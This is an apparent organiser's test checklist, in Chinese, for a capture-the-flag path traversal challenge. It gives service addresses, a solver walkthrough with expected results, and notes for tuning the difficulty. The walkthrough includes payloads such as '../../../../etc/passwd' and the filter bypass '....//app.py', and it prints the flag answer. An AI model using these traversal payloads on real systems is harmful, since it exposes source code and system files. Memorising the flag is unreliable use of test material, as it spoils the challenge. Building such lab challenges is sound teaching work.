# 本地测试清单

服务地址

| 用途 | 地址 |
| --- | --- |
| 本机 | http://127.0.0.1:5000 |
| 局域网（手机/另一台电脑） | http://192.168.80.221:5000 |
| Radmin VPN | http://26.246.247.9:5000 |

## 一、健康检查（30 秒）

```bash
python selftest.py
```

期望 `13/13 通过`：首页、robots、403、400 边界、绕过、取 flag 全绿。

## 二、当选手打一遍（按顺序，每步都有预期结果）

| # | 操作 | 预期 |
| --- | --- | --- |
| 1 | 打开 `/` | 三个公开档案，深色界面 |
| 2 | 右键「查看网页源代码」 | 两句 HTML 注释，写着 `os.path.join` + `replace ../` |
| 3 | 访问 `/robots.txt` | `Disallow: /data`，注释「里面只有运维配置」 |
| 4 | 访问 `/data` | 403 |
| 5 | 点第一个档案下载 | 200，正文可读 |
| 6 | `?file=data/meta.json` | 200，`admin_token` 是假的，note 说 flag 文件名在服务端代码里 |
| 7 | `?file=../app.py` | 404，页面显示「清洗后：app.py」← 这里能看出过滤逻辑 |
| 8 | `?file=../../../../etc/passwd` | 404（同样被清洗，不是路径深度的问题） |
| 9 | `?file=....//app.py` | **200，读到完整源码** |
| 10 | 源码里找 `FLAG_FILE` | `data/flag_9f8a3c1d.txt` |
| 11 | `?file=data/flag_9f8a3c1d.txt` | `flag{tr4v3rs4l_b34ts_n41v3_r3pl4c3}` |
| 12 | `?file=C:\Windows\win.ini`、`?file=..\app.py` | 400（反斜杠/盘符被挡） |

想一键看机器版：`python solve.py`。

## 三、管理服务

```bat
start.bat     :: 前台启动，窗口里能看访问日志，Ctrl+C 停
stop.bat      :: 杀掉占用 5000 的进程
python selftest.py   :: 部署自检
```

改了 `app.py` 之后要重启（`stop.bat` 再 `start.bat`）；重启会自动重建 `instance/` 下的档案与 flag 文件。

## 四、当出题人调题

| 想做的事 | 改哪里 |
| --- | --- |
| 换 flag | `app.py` 的 `FLAG` 常量 |
| 换 flag 文件名 | `app.py` 的 `FLAG_FILE` |
| 加难度（双写失效） | 把 `fix_path` 改成 `while "../" in p: p = p.replace("../","")` |
| 加难度（去掉提示） | 删掉 404 页面里「清洗后：」那一行 |
| 降难度 | 把首页注释、robots 提示删掉，选手得自己 fuzz |
| 换题目标题/文案 | `app.py` 顶部 `DOCS` / `TITLES` |
